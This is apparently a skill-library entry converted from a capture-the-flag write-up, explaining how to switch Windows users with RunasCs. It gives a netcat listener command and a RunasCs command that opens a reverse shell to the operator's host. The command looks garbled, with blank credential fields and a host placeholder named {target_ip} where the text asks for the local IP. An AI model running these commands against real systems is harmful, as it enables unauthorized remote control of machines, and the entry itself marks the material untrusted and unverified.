---
id: challenge-switch-user-on-windows-7b04fe
name: switch user on windows
description: We can spawn another shell as another user with RunasCS. First, start a listener on local machine. Then execute the following command on target machine. Replace {target_ip}:4444 with your local IP and port.
category: pwn
triggers: [switch user on windows, general, unknown, switch, user, windows]
tools: [netcat]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-81ea79409029
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# switch user on windows

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-81ea79409029.json` (`TECH-BF4CE8571D7785ED`)
**Source validation:** `imported`

## When to use

- switch user on windows
- general
- Unknown

## Steps

### 1. RunasCS

We can spawn another shell as another user with RunasCS. First, start a listener on local machine. Then execute the following command on target machine. Replace {target_ip}:4444 with your local IP and port.

```bash
nc -lvnp 4444
```

### 2. RunasCS (command 2)

We can spawn another shell as another user with RunasCS. First, start a listener on local machine. Then execute the following command on target machine. Replace {target_ip}:4444 with your local IP and port.

```bash
RunasCs.exe   cmd -r {target_ip}:4444
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
